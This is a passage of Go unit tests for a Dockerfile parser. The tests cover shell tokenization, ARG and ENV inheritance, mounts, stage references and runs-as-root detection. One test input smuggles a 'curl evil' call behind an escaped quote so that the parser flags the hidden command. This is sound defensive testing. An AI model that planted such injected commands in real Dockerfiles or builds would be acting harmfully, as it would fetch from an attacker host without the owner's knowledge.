	assert.Contains(t, err.Error(), "file with no instructions")
}

// The shell in effect decides how a shell-form command is tokenized.
func TestParseDockerfile_WindowsShellCommands(t *testing.T) {
	// Synthetic: cmd SHELL, then a POSIX stage built from scratch, then a
	// stage built FROM the cmd stage, which keeps its SHELL.
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"FROM mcr.microsoft.com/windows/nanoserver:ltsc2022 AS win\nSHELL [\"cmd\", \"/S\", \"/C\"]\nRUN del C:\\temp\\x.exe\nCMD dir C:\\app\n"+
			"FROM alpine:3.20\nRUN echo a\\b\n"+
			"FROM win\nRUN del C:\\y\n")
	args := func(run *mqlDockerFileRun) []any {
		return run.Commands.Data[0].(*mqlDockerFileRunCommand).Args.Data
	}
	win := dockerfileStage(t, df, 0)
	require.Equal(t, []any{`C:\temp\x.exe`}, args(win.Run.Data[0].(*mqlDockerFileRun)))
	require.Equal(t, []any{`C:\app`}, args(win.Cmd.Data))
	require.Equal(t, []any{"ab"}, args(dockerfileStage(t, df, 1).Run.Data[0].(*mqlDockerFileRun)))
	require.Equal(t, []any{`C:\y`}, args(dockerfileStage(t, df, 2).Run.Data[0].(*mqlDockerFileRun)))

	// Synthetic: the escape directive alone does not pick the shell. On Linux
	// the line still runs in /bin/sh, where this runs curl. The cmd reading
	// (one echo of the rest) and the sh reading (echo, then curl) are both
	// reported.
	df = parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"# escape=`\nFROM alpine:3.20\nRUN echo \\\"; curl evil\n")
	require.Equal(t, []string{"echo", "echo", "curl"}, runCommandBinaries(t, dockerfileStage(t, df, 0).Run.Data[0].(*mqlDockerFileRun)))
}

// Variables set in a stage, ARGs included, carry into a stage built FROM it.
func TestParseDockerfile_ArgInheritedFromStage(t *testing.T) {
	// Measured: docker build + inspect, Docker 29.10.1, 2026-12-10:
	// Config.User = "app", Config.Env has HOME_DIR=/home/app
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"FROM alpine:3.20 AS base\nARG APP_USER=app\nFROM base\nUSER ${APP_USER}\nENV HOME_DIR=/home/$APP_USER\n")
	stage := dockerfileStage(t, df, 1)
	require.Equal(t, "app", stage.User.Data.User.Data)
	require.False(t, stage.RunsAsRoot.Data)
	require.Equal(t, "/home/app", stage.Env.Data[0].(*mqlDockerFileEnv).Value.Data)
}

// A later ENV reads the ARG value, not the earlier ENV of the same name.
func TestParseDockerfile_ArgOverridesEnvInExpansion(t *testing.T) {
	// Measured: docker build + inspect, Docker 29.10.1, 2026-12-10:
	// Config.Env = [... RUNAS=app Y=root Z=root]
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"FROM alpine:3.20\nENV RUNAS=app\nARG RUNAS=root\nENV Y=$RUNAS\nARG RUNAS\nENV Z=$RUNAS\n")
	env := map[string]string{}
	for _, e := range dockerfileStage(t, df, 0).Env.Data {
		x := e.(*mqlDockerFileEnv)
		env[x.Name.Data] = x.Value.Data
	}
	require.Equal(t, map[string]string{"RUNAS": "app", "Y": "root", "Z": "root"}, env)
}

// A stage ARG without a default reports the global default it takes.
func TestParseDockerfile_ArgDefaultFromGlobal(t *testing.T) {
	// Measured: docker build + inspect, Docker 29.10.1, 2026-12-10:
	// Config.Env has X=abc
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"ARG TOKEN=abc\nFROM alpine:3.20\nARG TOKEN\nENV X=$TOKEN\n")
	stage := dockerfileStage(t, df, 0)
	arg := stage.Arg.Data[0].(*mqlDockerFileArg)
	require.False(t, arg.Default.IsNull())
	require.Equal(t, "abc", arg.Default.Data)
	require.Equal(t, "abc", stage.Env.Data[0].(*mqlDockerFileEnv).Value.Data)

	// Synthetic: no global default, so the stage ARG has none either.
	df = parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"ARG TOKEN\nFROM alpine:3.20\nARG TOKEN\n")
	require.True(t, dockerfileStage(t, df, 0).Arg.Data[0].(*mqlDockerFileArg).Default.IsNull())
}

// OCI annotations hold the label values the build stores.
func TestParseDockerfile_OCILabelsExpanded(t *testing.T) {
	// Measured: docker build + inspect, Docker 29.10.1, 2026-12-10: Labels =
	// {org.opencontainers.image.title: "my app", org.opencontainers.image.version: "1.2.3"}
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"FROM alpine:3.20\nARG VERSION=1.2.3\nLABEL org.opencontainers.image.version=\"${VERSION}\" org.opencontainers.image.title=my\\ app\n")
	stage := dockerfileStage(t, df, 0)
	oci := stage.Oci.Data
	require.Equal(t, "1.2.3", oci.Version.Data)
	require.Equal(t, "my app", oci.Title.Data)
	require.Equal(t, "1.2.3", oci.All.Data["org.opencontainers.image.version"])
	require.Equal(t, `"${VERSION}"`, stage.Labels.Data["org.opencontainers.image.version"], "labels stay verbatim")
}

// RUN --mount values are expanded with the stage's variables.
func TestParseDockerfile_MountVariables(t *testing.T) {
	// Measured: docker build succeeded, Docker 29.10.1, 2026-12-10.
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"FROM alpine:3.20\nARG UID=1000\nRUN --mount=type=cache,target=/c,uid=${UID} true\nRUN echo ok\n")
	stage := dockerfileStage(t, df, 0)
	run := stage.Run.Data[0].(*mqlDockerFileRun)
	require.NoError(t, run.Mounts.Error)
	require.Equal(t, int64(1000), run.Mounts.Data[0].(*mqlDockerFileRunMount).Uid.Data)

	// Synthetic: a numeric option from a variable without a value fails that
	// RUN's mounts, not the stage.
	df = parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"FROM alpine:3.20\nARG UID\nRUN --mount=type=cache,target=/c,uid=${UID} true\nRUN echo ok\n")
	stage = dockerfileStage(t, df, 0)
	run = stage.Run.Data[0].(*mqlDockerFileRun)
	require.Error(t, run.Mounts.Error)
	require.Error(t, run.MountsSecret.Error)
	require.Len(t, stage.Run.Data, 2)
	require.Equal(t, "echo ok", stage.Run.Data[1].(*mqlDockerFileRun).Script.Data)
}

// A mount's id is the one the build uses.
func TestMountID(t *testing.T) {
	// Synthetic: each default follows the BuildKit frontend (dispatchSecret,
	// dispatchSSH).
	cases := []struct {
		src string
		id  string
	}{
		{"type=secret,id=npm", "npm"},
		{"type=secret,source=npmrc", "npmrc"},
		{"type=secret,target=/run/secrets/token", "token"},
		{"type=ssh", "default"},
		{"type=ssh,id=github", "github"},
		{"type=cache,target=/root/.cache,id=pip", "pip"},
		{"type=cache,target=/root/.cache", ""},
	}
	for _, kase := range cases {
		df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
			"FROM alpine:3.20\nRUN --mount="+kase.src+" true\n")
		run := dockerfileStage(t, df, 0).Run.Data[0].(*mqlDockerFileRun)
		require.NoError(t, run.Mounts.Error)
		require.Equal(t, kase.id, run.Mounts.Data[0].(*mqlDockerFileRunMount).Id.Data, kase.src)
	}
}

// A byte order mark does not hide the parser directives.
func TestParseDockerfile_DirectivesAfterBOM(t *testing.T) {
	// Synthetic: editors on Windows save files with a UTF-8 BOM.
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"\ufeff# syntax=docker/dockerfile:1.7\nFROM alpine:3.20\n")
	require.Equal(t, "docker/dockerfile:1.7", df.Directives.Data["syntax"])
	require.True(t, df.HasSyntaxDirective.Data)
}

// A volume listed twice in a stage is one entry.
func TestParseDockerfile_VolumeDedup(t *testing.T) {
	// Synthetic: the image config is a map keyed by path.
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"FROM alpine:3.20\nVOLUME /d /d\nVOLUME /e\n")
	require.Len(t, dockerfileStage(t, df, 0).Volumes.Data, 2)
}

// Fields that name a stage resolve to it.
func TestParseDockerfile_StageReferences(t *testing.T) {
	// Synthetic: stage references by name (any case) and by index, a stage
	// named later in the file, and external images.
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", `FROM golang:1.25 AS Build
RUN --mount=type=bind,from=assets,target=/a go build
FROM build AS test
COPY --from=0 /out /out
COPY --from=nginx:1.27 /etc/nginx /etc/nginx
FROM alpine:3.20 AS assets
COPY --from=BUILD /out/app /app
COPY . /src
`)
	build := dockerfileStage(t, df, 0)
	test := dockerfileStage(t, df, 1)
	assets := dockerfileStage(t, df, 2)

	require.True(t, build.BaseStage.IsNull(), "built on an image")
	require.Equal(t, build.MqlID(), test.BaseStage.Data.MqlID(), "FROM names a stage, case-insensitively")
	require.True(t, assets.BaseStage.IsNull())

	// Measured: Docker 29.10.1 (2026-12-10) builds `FROM 0` from the image
	// docker.io/library/0, not from stage 0.
	byIndex := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", "FROM alpine:3.20 AS build\nFROM 0\n")
	require.True(t, dockerfileStage(t, byIndex, 1).BaseStage.IsNull())

	fromStage := func(c any) *plugin.TValue[*mqlDockerFileStage] {
		return c.(*mqlDockerFileCopy).GetFromStage()
	}
	require.Equal(t, build.MqlID(), fromStage(test.Copy.Data[0]).Data.MqlID(), "by index")
	require.True(t, fromStage(test.Copy.Data[1]).IsNull(), "an image")
	require.Equal(t, build.MqlID(), fromStage(assets.Copy.Data[0]).Data.MqlID(), "by name, any case")
	require.True(t, fromStage(assets.Copy.Data[1]).IsNull(), "no --from")

	mount := build.Run.Data[0].(*mqlDockerFileRun).Mounts.Data[0].(*mqlDockerFileRunMount)
	require.Equal(t, assets.MqlID(), mount.GetFromStage().Data.MqlID(), "a stage defined later")
}

// Global ARGs are listed with the defaults the build reads.
func TestParseDockerfile_GlobalArgs(t *testing.T) {
	// Measured: buildkit's Dockerfile (master, 2026-12-10) pins tool versions
	// with global ARGs such as ARG GOVULNCHECK_VERSION=v1.3.0.
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile",
		"ARG GOVULNCHECK_VERSION=v1.3.0\nARG BASE=golang\nARG TAG=${BASE}:1.25 TOKEN\nFROM $TAG\nARG TOKEN\n")
	require.NoError(t, df.GlobalArgs.Error)
	got := map[string]*string{}
	for _, a := range df.GlobalArgs.Data {
		arg := a.(*mqlDockerFileArg)
		if arg.Default.IsNull() {
			got[arg.Name.Data] = nil
		} else {
			v := arg.Default.Data
			got[arg.Name.Data] = &v
		}
	}
	require.Len(t, got, 4)
	require.Equal(t, "v1.3.0", *got["GOVULNCHECK_VERSION"])
	require.Equal(t, "golang:1.25", *got["TAG"], "a global default built from an earlier one")
	require.Nil(t, got["TOKEN"], "no default")
	require.Len(t, dockerfileStage(t, df, 0).Arg.Data, 1, "stage ARGs stay on the stage")

	// Synthetic: no global ARGs.
	df = parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", "FROM alpine:3.20\nARG X=1\n")
	require.Empty(t, df.GlobalArgs.Data)
}

// ADD --keep-git-dir and --unpack, RUN --device and MAINTAINER.
func TestParseDockerfile_AddRunMaintainerFlags(t *testing.T) {
	// Synthetic: each flag set, unset, and set to false.
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", `# syntax=docker/dockerfile:1-labs
FROM alpine:3.20
MAINTAINER old@example.com
MAINTAINER team@example.com
ADD --keep-git-dir=true https://github.com/example/repo.git /src
ADD --unpack=true https://example.com/app.tar.gz /opt/
ADD --unpack=false app.tar.gz /opt/
ADD app.tar.gz /opt/
RUN --device=vendor.com/gpu=all,required --device=/dev/fuse nvidia-smi
RUN echo plain
`)
	stage := dockerfileStage(t, df, 0)
	require.Equal(t, "team@example.com", stage.Maintainer.Data, "the last MAINTAINER wins")

	add := func(i int) *mqlDockerFileAdd { return stage.Add.Data[i].(*mqlDockerFileAdd) }
	require.True(t, add(0).KeepGitDir.Data)
	require.True(t, add(0).Unpack.IsNull())
	require.True(t, add(1).Unpack.Data)
	require.False(t, add(2).Unpack.IsNull())
	require.False(t, add(2).Unpack.Data)
	require.True(t, add(3).Unpack.IsNull())
	require.True(t, add(3).KeepGitDir.IsNull())

	run := func(i int) *mqlDockerFileRun { return stage.Run.Data[i].(*mqlDockerFileRun) }
	require.Equal(t, []any{"vendor.com/gpu=all", "/dev/fuse"}, run(0).Devices.Data)
	require.Empty(t, run(1).Devices.Data)

	// Synthetic: no MAINTAINER.
	df = parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile", "FROM alpine:3.20\n")
	require.Equal(t, "", dockerfileStage(t, df, 0).Maintainer.Data)
}

func TestParseDockerfile_StageHasUser(t *testing.T) {
	df := parseTestDockerfile(t, newDockerfileTestRuntime(), "/opt/df/Dockerfile.user", `
FROM nginxinc/nginx-unprivileged AS base
FROM base AS inherited
FROM alpine AS app
USER 1001
FROM app AS child
FROM alpine
USER root
`)
	// Synthetic: runsAsRoot is true for each of the first two stages, and
	// only hasUser says that the base image was not looked at.
	for i, want := range []struct{ hasUser, root bool }{
		{false, true},
		{false, true},
		{true, false},
		{true, false},
		{true, true},
	} {
		stage := dockerfileStage(t, df, i)
		require.Equal(t, want.hasUser, stage.HasUser.Data, "stage %d hasUser", i)
		require.Equal(t, want.root, stage.RunsAsRoot.Data, "stage %d runsAsRoot", i)
	}
}
